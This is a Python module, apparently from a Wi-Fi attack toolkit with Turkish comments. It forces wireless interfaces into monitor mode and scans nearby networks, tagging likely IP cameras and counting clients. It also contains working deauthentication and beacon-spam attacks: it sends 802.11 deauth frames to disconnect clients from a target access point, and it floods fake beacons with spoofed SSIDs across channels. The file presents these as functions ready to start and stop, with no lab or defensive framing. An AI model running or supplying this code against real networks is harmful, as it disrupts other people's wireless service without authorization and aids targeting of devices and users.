#!/usr/bin/env python3
import subprocess
import threading
import time
import os
import random
import shutil

SCAPY_AVAILABLE = False
try:
    from scapy.all import (Dot11, Dot11Beacon, Dot11Elt, Dot11Deauth,
                            Dot11Disas, RadioTap, sendp, sniff, conf)
    SCAPY_AVAILABLE = True
except ImportError:
    pass

_state = {
    'scanning': False, 'deauthing': False, 'beacon_spamming': False,
    'networks': [], 'packets_sent': 0, 'last_error': '', 'beacon_iface': ''
}
_scan_thread = None
_deauth_thread = None
_beacon_thread = None
_interface_busy = {}

def get_wireless_interfaces():
    ifaces = []
    try:
        if os.path.exists('/sys/class/net'):
            for iface in os.listdir('/sys/class/net'):
                if (os.path.exists(f'/sys/class/net/{iface}/wireless') or
                        os.path.exists(f'/sys/class/net/{iface}/phy80211')):
                    ifaces.append(iface)
    except Exception as e:
        _state['last_error'] = str(e)
    return sorted(ifaces)

def get_available_interface(preferred: str = None, task_name: str = 'TASK') -> str:
    ifaces = get_wireless_interfaces()
    if not ifaces:
        return None
    if preferred and preferred in ifaces and not _interface_busy.get(preferred):
        return preferred
    for iface in ifaces:
        if not _interface_busy.get(iface):
            return iface
    return preferred or ifaces[0]

def _kill_nm_on_iface(iface: str):
    """NetworkManager'ı interface'den kopar."""
    try:
        subprocess.run(['sudo', 'nmcli', 'device', 'disconnect', iface],
                       capture_output=True, timeout=5)
    except Exception:
        pass
    try:
        subprocess.run(['sudo', 'nmcli', 'device', 'set', iface, 'managed', 'no'],
                       capture_output=True, timeout=5)
    except Exception:
        pass

def set_monitor_mode(iface: str) -> bool:
    """
    Interface'i monitor moda alır ve başarıyı doğrular.
    NetworkManager'ı önce koparır, airmon-ng fallback'i dener.
    """
    try:
        _kill_nm_on_iface(iface)
        time.sleep(0.3)
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'down'],
                       capture_output=True, timeout=5)
        r = subprocess.run(['sudo', 'iw', 'dev', iface, 'set', 'type', 'monitor'],
                           capture_output=True, timeout=5)
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'up'],
                       capture_output=True, timeout=5)
        time.sleep(0.5)

                 
        chk = subprocess.run(['iw', 'dev', iface, 'info'],
                              capture_output=True, text=True, timeout=3)
        if 'monitor' in chk.stdout:
            return True

                             
        if shutil.which('airmon-ng'):
            subprocess.run(['sudo', 'airmon-ng', 'check', 'kill'],
                           capture_output=True, timeout=8)
            ar = subprocess.run(['sudo', 'airmon-ng', 'start', iface],
                                capture_output=True, text=True, timeout=10)
            if 'monitor mode' in ar.stdout.lower():
                return True

                           
        subprocess.run(['sudo', 'iwconfig', iface, 'mode', 'monitor'],
                       capture_output=True, timeout=5)
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'up'],
                       capture_output=True, timeout=5)
        time.sleep(0.3)
        chk2 = subprocess.run(['iw', 'dev', iface, 'info'],
                               capture_output=True, text=True, timeout=3)
        return 'monitor' in chk2.stdout

    except Exception as e:
        _state['last_error'] = f'Monitor mode failed on {iface}: {e}'
        return False

def set_managed_mode(iface: str):
    try:
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'down'],
                       capture_output=True, timeout=5)
        subprocess.run(['sudo', 'iw', 'dev', iface, 'set', 'type', 'managed'],
                       capture_output=True, timeout=5)
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'up'],
                       capture_output=True, timeout=5)
        subprocess.run(['sudo', 'nmcli', 'device', 'set', iface, 'managed', 'yes'],
                       capture_output=True, timeout=5)
    except Exception:
        pass

def set_channel(iface: str, channel: int):
    try:
        subprocess.run(['sudo', 'iw', 'dev', iface, 'set', 'channel', str(channel)],
                       capture_output=True, timeout=3)
    except Exception:
        pass

def nmcli_scan() -> list:
    networks = []
    try:
        result = subprocess.run(
            ['nmcli', '-t', '-f', 'SSID,BSSID,CHAN,FREQ,SIGNAL,SECURITY',
             'dev', 'wifi', 'list', '--rescan', 'yes'],
            capture_output=True, text=True, timeout=8
        )
        for line in result.stdout.strip().splitlines():
            clean_line = line.replace('\\:', '__COLON__')
            parts = clean_line.split(':')
            if len(parts) >= 6:
                raw_ssid = parts[0].replace('__COLON__', ':').strip()
                ssid = raw_ssid if raw_ssid else '<Hidden>'
                bssid = parts[1].replace('__COLON__', ':').strip()
                chan = parts[2].strip()
                signal = parts[4].strip()
                sec = parts[5].strip()
                is_cam = any(kw in ssid.lower() for kw in
                             ['ipcam', 'camera', 'cam', 'hik', 'ipc', 'dvr', 'nvr'])
                if bssid and bssid != '--':
                    networks.append({
                        'ssid': ssid, 'bssid': bssid, 'channel': chan,
                        'rssi': int(signal) - 100 if signal.isdigit() else -60,
                        'auth': sec or 'OPEN', 'is_camera': is_cam
                    })
    except Exception as e:
        _state['last_error'] = str(e)
    return networks

_bssid_clients = {}

def _scapy_packet_handler(pkt):
    if not SCAPY_AVAILABLE:
        return
    if pkt.haslayer(Dot11Beacon):
        bssid = pkt[Dot11].addr2
        ssid = (pkt[Dot11Elt].info.decode(errors='replace')
                if pkt.haslayer(Dot11Elt) else '<Hidden>')
        rssi = -(256 - pkt.dBm_AntSignal) if hasattr(pkt, 'dBm_AntSignal') else -70
        chan = (int(pkt[RadioTap].Channel // 5 - 1000)
                if pkt.haslayer(RadioTap) and hasattr(pkt[RadioTap], 'Channel') else 0)
        if bssid not in _bssid_clients:
            _bssid_clients[bssid] = set()
        existing_net = next((n for n in _state['networks'] if n['bssid'] == bssid), None)
        if not existing_net:
            _state['networks'].append({
                'ssid': ssid or '<Hidden>', 'bssid': bssid,
                'channel': str(chan) if chan > 0 else '6',
                'rssi': rssi, 'auth': 'WPA2',
                'is_camera': any(kw in (ssid or '').lower()
                                 for kw in ['ipcam', 'camera', 'cam', 'hik', 'dvr']),
                'clients_count': len(_bssid_clients[bssid])
            })
        else:
            existing_net['clients_count'] = len(_bssid_clients[bssid])
            if chan > 0:
                existing_net['channel'] = str(chan)
    elif pkt.haslayer(Dot11):
        addr1 = pkt[Dot11].addr1
        addr2 = pkt[Dot11].addr2
        addr3 = pkt[Dot11].addr3
        ignore = ['ff:ff:ff:ff:ff:ff', '00:00:00:00:00:00', None]
        if addr1 and addr1 in _bssid_clients and addr2 not in ignore and addr2 != addr1:
            _bssid_clients[addr1].add(addr2)
            net = next((n for n in _state['networks'] if n['bssid'] == addr1), None)
            if net:
                net['clients_count'] = len(_bssid_clients[addr1])
        elif addr2 and addr2 in _bssid_clients and addr1 not in ignore and addr1 != addr2:
            _bssid_clients[addr2].add(addr1)
            net = next((n for n in _state['networks'] if n['bssid'] == addr2), None)
            if net:
                net['clients_count'] = len(_bssid_clients[addr2])
        elif addr3 and addr3 in _bssid_clients:
            client_mac = addr1 if addr1 != addr3 else addr2
            if client_mac and client_mac not in ignore and client_mac != addr3:
                _bssid_clients[addr3].add(client_mac)
                net = next((n for n in _state['networks'] if n['bssid'] == addr3), None)
                if net:
                    net['clients_count'] = len(_bssid_clients[addr3])

def scan_wifi_monitor(iface: str, duration: int = 10):
    if not SCAPY_AVAILABLE:
        _state['last_error'] = 'Scapy not installed. pip3 install scapy'
        _state['networks'] = nmcli_scan()
        return
    _state['scanning'] = True
    if not set_monitor_mode(iface):
        _state['networks'] = nmcli_scan()
        _state['scanning'] = False
        return
    try:
        for ch in range(1, 14):
            if not _state['scanning'] or _interface_busy.get(iface):
                break
            set_channel(iface, ch)
            sniff(iface=iface, prn=_scapy_packet_handler, timeout=0.8, store=False)
    finally:
        set_managed_mode(iface)
        _state['scanning'] = False

def start_wifi_scan(iface: str = None):
    global _scan_thread
    ifaces = get_wireless_interfaces()
    if not iface or iface not in ifaces:
        iface = 'wlan0' if 'wlan0' in ifaces else ifaces[0] if ifaces else 'wlan0'
    instant_nets = nmcli_scan()
    for net in instant_nets:
        bssid = net['bssid']
        net['clients_count'] = len(_bssid_clients.get(bssid, set()))
    _state['networks'] = instant_nets
    if not iface or not SCAPY_AVAILABLE:
        return {'status': 'ok', 'method': 'nmcli', 'iface': iface,
                'count': len(_state['networks'])}
    _scan_thread = threading.Thread(target=scan_wifi_monitor,
                                    args=(iface, 12), daemon=True)
    _scan_thread.start()
    try:
        import gps_engine
        gps_engine.add_wardrive_networks(_state['networks'])
    except Exception:
        pass
    return {'status': 'started', 'method': 'hybrid_nmcli_scapy', 'iface': iface,
            'count': len(_state['networks'])}

def _deauth_worker(iface: str, bssid: str, client: str, count: int, channel: int):
    if not SCAPY_AVAILABLE:
        _state['last_error'] = 'Scapy required for Deauth'
        return
    _interface_busy[iface] = 'DEAUTH'
    set_monitor_mode(iface)
    set_channel(iface, channel)
    pkt = (RadioTap() /
           Dot11(addr1=client, addr2=bssid, addr3=bssid) /
           Dot11Deauth(reason=7))
    try:
        for i in range(count):
            if not _state['deauthing']:
                break
            sendp(pkt, iface=iface, verbose=False)
            _state['packets_sent'] += 1
            time.sleep(0.05)
    finally:
        set_managed_mode(iface)
        _interface_busy.pop(iface, None)
        _state['deauthing'] = False

def start_deauth(bssid: str, channel: int = 6,
                 client: str = 'ff:ff:ff:ff:ff:ff',
                 count: int = 100, iface: str = None):
    global _deauth_thread
    iface = get_available_interface(preferred=iface, task_name='DEAUTH')
    if not iface:
        return {'status': 'error', 'msg': 'No wireless interface found'}
    _state['deauthing'] = True
    _state['packets_sent'] = 0
    _deauth_thread = threading.Thread(
        target=_deauth_worker,
        args=(iface, bssid, client, count, channel),
        daemon=True
    )
    _deauth_thread.start()
    return {'status': 'started', 'target': bssid, 'channel': channel,
            'count': count, 'iface': iface}

def stop_deauth():
    _state['deauthing'] = False
    return {'status': 'stopped'}

_BEACON_SSIDS = [
    'FREE_WIFI_NO_PASSWORD', 'SCR_CYBER_MESH', 'SCR_Terminal_AP',
    'DARKCITY_NODE', 'GHOST_NET_7G', 'FBI_SURVEILLANCE_VAN',
    'NOT_YOUR_NETWORK', 'SKYNET_LOCAL', 'HackThePlanet',
    'NEON_GHOST_AP', 'VOID_NET_X', 'TERMINAL_RECON_AP'
]

def _build_beacon_pkt(ssid: str, mac: str, channel: int):
    """
    Timestamp dahil tam 802.11 beacon frame oluşturur.
    Timestamp eksikliği bazı adaptörlerin paketi reddetmesine yol açar.
    """
    import struct
    timestamp = struct.pack('<Q', int(time.time() * 1e6) & 0xFFFFFFFFFFFFFFFF)
    ssid_bytes = ssid.encode('utf-8')[:32] if isinstance(ssid, str) else ssid[:32]

    pkt = (
        RadioTap() /
        Dot11(type=0, subtype=8,
              addr1='ff:ff:ff:ff:ff:ff', addr2=mac, addr3=mac,
              SC=0) /
        Dot11Beacon(cap=0x0431, timestamp=int.from_bytes(timestamp, 'little'),
                    beacon_interval=100) /
        Dot11Elt(ID='SSID', info=ssid_bytes) /
        Dot11Elt(ID='Rates', info=b'\x82\x84\x8b\x96\x0c\x12\x18\x24') /
        Dot11Elt(ID='DSset', info=bytes([channel])) /
        Dot11Elt(ID='TIM', info=b'\x00\x01\x00\x00')
    )
    return pkt

def _beacon_worker(iface: str, ssids: list):
    if not SCAPY_AVAILABLE:
        _state['last_error'] = 'Scapy required for Beacon Spam'
        _state['beacon_spamming'] = False
        return

    _interface_busy[iface] = 'BEACON_SPAM'
    _state['beacon_iface'] = iface

                                     
    if not set_monitor_mode(iface):
        _state['last_error'] = (
            f'[!] {iface} monitor moda alınamadı. '
            'sudo airmon-ng check kill — sonra tekrar dene.'
        )
        _state['beacon_spamming'] = False
        _interface_busy.pop(iface, None)
        return

                                                                     
    channel_cycle = list(range(1, 12))
    ch_idx = 0
    pkts_per_channel = max(1, len(ssids))                                    

    try:
        while _state['beacon_spamming']:
                             
            ch = channel_cycle[ch_idx % len(channel_cycle)]
            ch_idx += 1
            set_channel(iface, ch)

                                             
            for ssid in ssids:
                if not _state['beacon_spamming']:
                    break
                try:
                    mac = '02:%02x:%02x:%02x:%02x:%02x' % tuple(
                        random.randint(0, 255) for _ in range(5)
                    )
                    pkt = _build_beacon_pkt(ssid, mac, ch)
                    sendp(pkt, iface=iface, verbose=False, realtime=True)
                    _state['packets_sent'] += 1
                except Exception as e:
                    err = str(e)
                    _state['last_error'] = err
                                                                   
                    if 'no such device' in err.lower() or 'permission' in err.lower():
                        _state['beacon_spamming'] = False
                        break
                time.sleep(0.03)

            time.sleep(0.05)                             

    except Exception as e:
        _state['last_error'] = str(e)
    finally:
        set_managed_mode(iface)
        _interface_busy.pop(iface, None)
        _state['beacon_spamming'] = False
        _state['beacon_iface'] = ''

def start_beacon_spam(ssids: list = None, iface: str = None):
    global _beacon_thread

    if not SCAPY_AVAILABLE:
        return {'status': 'error', 'msg': 'Scapy yüklü değil: pip install scapy'}

                              
    if _state['beacon_spamming']:
        stop_beacon_spam()
        time.sleep(0.5)

    iface = get_available_interface(preferred=iface, task_name='BEACON_SPAM')
    if not iface:
        return {'status': 'error', 'msg': 'Kablosuz arayüz bulunamadı'}

    ssids = ssids or _BEACON_SSIDS
    _state['beacon_spamming'] = True
    _state['packets_sent'] = 0
    _state['last_error'] = ''

    _beacon_thread = threading.Thread(
        target=_beacon_worker,
        args=(iface, ssids),
        daemon=True
    )
    _beacon_thread.start()
    return {'status': 'started', 'ssid_count': len(ssids), 'iface': iface}

def stop_beacon_spam():
    _state['beacon_spamming'] = False
    return {'status': 'stopped', 'packets_sent': _state['packets_sent']}

def get_networks():
    return _state['networks']

def get_state():
    return _state

def is_scanning():
    return _state['scanning']

def is_deauthing():
    return _state['deauthing']

def is_beacon_spam():
    return _state['beacon_spamming']

def packets_sent():
    return _state['packets_sent']

def _mock_networks():
    return [
        {'ssid': 'CYBER_LAB_5G', 'bssid': 'A4:2B:B0:11:22:33', 'channel': '36',
         'rssi': -42, 'auth': 'WPA2-PSK', 'is_camera': False, 'clients_count': 4},
        {'ssid': 'IP_CAMERA_FRONT', 'bssid': '00:1A:2B:3C:4D:5E', 'channel': '6',
         'rssi': -58, 'auth': 'OPEN', 'is_camera': True, 'clients_count': 2},
        {'ssid': 'DarkNet_Mesh', 'bssid': 'DE:AD:BE:EF:CA:FE', 'channel': '1',
         'rssi': -71, 'auth': 'WPA3', 'is_camera': False, 'clients_count': 7},
        {'ssid': 'SCR_Terminal_AP', 'bssid': 'EC:62:60:88:99:AA', 'channel': '11',
         'rssi': -35, 'auth': 'WPA2-PSK', 'is_camera': False, 'clients_count': 3},
        {'ssid': 'Guest_Free_WiFi', 'bssid': '12:34:56:78:90:AB', 'channel': '6',
         'rssi': -80, 'auth': 'OPEN', 'is_camera': False, 'clients_count': 12},
        {'ssid': 'SKYNET_LOCAL', 'bssid': 'AA:BB:CC:DD:EE:FF', 'channel': '3',
         'rssi': -63, 'auth': 'WPA2-EAP', 'is_camera': False, 'clients_count': 1}
    ]
